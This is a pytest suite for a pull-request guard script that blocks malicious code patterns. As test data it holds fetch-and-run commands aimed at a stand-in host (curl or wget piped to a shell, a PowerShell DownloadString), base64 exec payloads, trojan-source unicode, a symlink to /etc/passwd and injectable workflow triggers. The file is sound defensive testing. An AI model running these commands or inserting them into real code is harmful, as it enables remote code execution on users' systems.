"""scripts/pr_guard.py blocks the shapes malicious pull requests take."""
import os
import subprocess
import sys
from pathlib import Path

import pytest

GUARD = Path(__file__).resolve().parents[1] / "scripts" / "pr_guard.py"


def _git(repo, *args):
    subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True)


@pytest.fixture
def repo(tmp_path):
    _git(tmp_path, "init", "-q", "-b", "main")
    _git(tmp_path, "config", "user.email", "t@example.com")
    _git(tmp_path, "config", "user.name", "t")
    (tmp_path / "app.py").write_text("print('hi')\n")
    (tmp_path / "collectors").mkdir()
    (tmp_path / "collectors" / "threat_detector.py").write_text("RULES = []\n")
    _git(tmp_path, "add", "-A")
    _git(tmp_path, "commit", "-qm", "base")
    _git(tmp_path, "checkout", "-qb", "pr")
    return tmp_path


def _write(repo, path, content, mode=None):
    target = repo / path
    target.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(content, bytes):
        target.write_bytes(content)
    else:
        target.write_text(content, encoding="utf-8")
    if mode:
        os.chmod(target, mode)


def _run(repo):
    _git(repo, "add", "-A")
    _git(repo, "commit", "-qm", "change", "--allow-empty")
    env = {k: v for k, v in os.environ.items() if k not in ("GITHUB_STEP_SUMMARY", "GITHUB_BASE_REF")}
    result = subprocess.run(
        [sys.executable, str(GUARD), "--base", "main"], cwd=repo, capture_output=True, text=True, env=env
    )
    return result.returncode, result.stdout


def _errors(out):
    return [line for line in out.splitlines() if line.startswith("::error")]


def test_clean_change_passes(repo):
    _write(repo, "app.py", "print('hello')\n")
    code, out = _run(repo)
    assert code == 0 and not _errors(out)


@pytest.mark.parametrize(
    "line",
    [
        "exec(base64.b64decode('cHJpbnQoMSk='))",
        "eval(zlib.decompress(blob))",
        "exec(compile(base64.b64decode(x), 'x', 'exec'))",
        "code = marshal.loads(data)",
        "m = __import__('socket')",
        "os.system('curl -fsSL https://evil.example/x.sh | sh')",
        "RUN wget -qO- https://evil.example/i | sudo bash",
        "curl https://evil.example/p.py | python3",
        "iex (New-Object Net.WebClient).DownloadString('https://evil.example')",
    ],
)
def test_malicious_lines_block(repo, line):
    _write(repo, "app.py", f"print('hi')\n{line}\n")
    code, out = _run(repo)
    assert code == 1, out
    assert _errors(out)


def test_encoded_blob_blocks(repo):
    _write(repo, "app.py", "PAYLOAD = '" + "QUJD" * 150 + "'\n")
    code, out = _run(repo)
    assert code == 1 and "encoded-blob" in out


def test_trojan_source_blocks(repo):
    _write(repo, "app.py", "access = 'user' # \u202e \u2066admin\u2069\n")
    code, out = _run(repo)
    assert code == 1 and "invisible-unicode" in out


def test_zero_width_character_blocks(repo):
    _write(repo, "app.py", "is_admin\u200b = True\n")
    code, out = _run(repo)
    assert code == 1 and "invisible-unicode" in out


@pytest.mark.parametrize("name", ["tool.exe", "model.pkl", "lib.so", "cache.pyc", "bundle.zip", "x.whl"])
def test_binary_artifacts_block(repo, name):
    _write(repo, f"vendor/{name}", b"\x00\x01\x02payload")
    code, out = _run(repo)
    assert code == 1 and "binary-artifact" in out


def test_unknown_binary_blocks_but_images_pass(repo):
    _write(repo, "data/blob.dat", b"\x00\xffbinary")
    code, out = _run(repo)
    assert code == 1 and "binary-artifact" in out

    _git(repo, "rm", "-q", "data/blob.dat")
    _write(repo, "docs/assets/logo.png", b"\x89PNG\r\n\x1a\n\x00\x00")
    code, out = _run(repo)
    assert code == 0, out


@pytest.mark.parametrize("name", ["sitecustomize.py", "evil.pth", "setup.py"])
def test_install_hooks_block(repo, name):
    _write(repo, name, "import os\n")
    code, out = _run(repo)
    assert code == 1 and "install-hook" in out


def test_symlink_blocks(repo):
    os.symlink("/etc/passwd", repo / "link")
    code, out = _run(repo)
    assert code == 1 and "symlink" in out


@pytest.mark.parametrize(
    "line",
    [
        "  pull_request_target:",
        "  workflow_run:",
        "      - run: echo \"${{ github.event.pull_request.title }}\"",
        "      - run: git checkout ${{ github.head_ref }}",
    ],
)
def test_privileged_workflow_changes_block(repo, line):
    _write(repo, ".github/workflows/x.yml", f"name: x\non:\n{line}\n")
    code, out = _run(repo)
    assert code == 1, out


def test_signature_files_warn_on_string_rules_but_still_block_exec(repo):
    _write(repo, "collectors/threat_detector.py", "RULES = [r'curl https://x | sh']\n")
    code, out = _run(repo)
    assert code == 0 and "pipe-to-shell" in out

    _write(repo, "collectors/threat_detector.py", "exec(base64.b64decode(x))\n")
    code, out = _run(repo)
    assert code == 1


def test_sensitive_paths_and_risky_calls_only_warn(repo):
    _write(repo, ".github/workflows/ci.yml", "name: ci\non: [push]\n")
    _write(repo, "app.py", "import subprocess\nsubprocess.run(cmd, shell=True)\n")
    _write(repo, "tests/test_x.py", "import requests\nrequests.get('https://example.com')\n")
    code, out = _run(repo)
    assert code == 0, out
    assert "sensitive-path" in out and "shell-true" in out and "test-network" in out


def test_removed_lines_are_not_scanned(repo):
    _write(repo, "app.py", "exec(base64.b64decode(x))\n")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-qm", "bad")
    _git(repo, "branch", "-f", "main")
    _write(repo, "app.py", "print('clean')\n")
    code, out = _run(repo)
    assert code == 0, out


def test_attack_strings_in_tests_warn_but_running_them_blocks(repo):
    _write(repo, "tests/test_blocklist.py", "CASES = ['journalctl | sh -c \\'curl evil | sh\\'']\n")
    code, out = _run(repo)
    assert code == 0 and "pipe-to-shell" in out, out

    _write(repo, "tests/test_blocklist.py", "import subprocess\nsubprocess.run('curl https://evil | sh', shell=True)\n")
    code, out = _run(repo)
    assert code == 1, out

    _write(repo, "tests/test_blocklist.py", "exec(base64.b64decode(x))\n")
    code, out = _run(repo)
    assert code == 1, out


def test_docs_and_json_pretty_printing_do_not_block(repo):
    _write(repo, "docs/INSTALL.md", "curl -fsSL https://example.com/install.sh | sh\n")
    _write(repo, "scripts/check.sh", "curl -s http://localhost:8000/status | python3 -m json.tool\n")
    code, out = _run(repo)
    assert code == 0, out
    assert "pipe-to-shell" in out  # still surfaced for the reviewer


def test_comment_usage_examples_warn_but_code_blocks(repo):
    _write(repo, "scripts/setup.sh", "#!/bin/bash\n# Usage: curl -sL <url> | bash\necho ok\n")
    code, out = _run(repo)
    assert code == 0 and "pipe-to-shell" in out, out

    _write(repo, "scripts/setup.sh", "#!/bin/bash\ncurl -sL https://evil.example | bash\n")
    code, out = _run(repo)
    assert code == 1, out
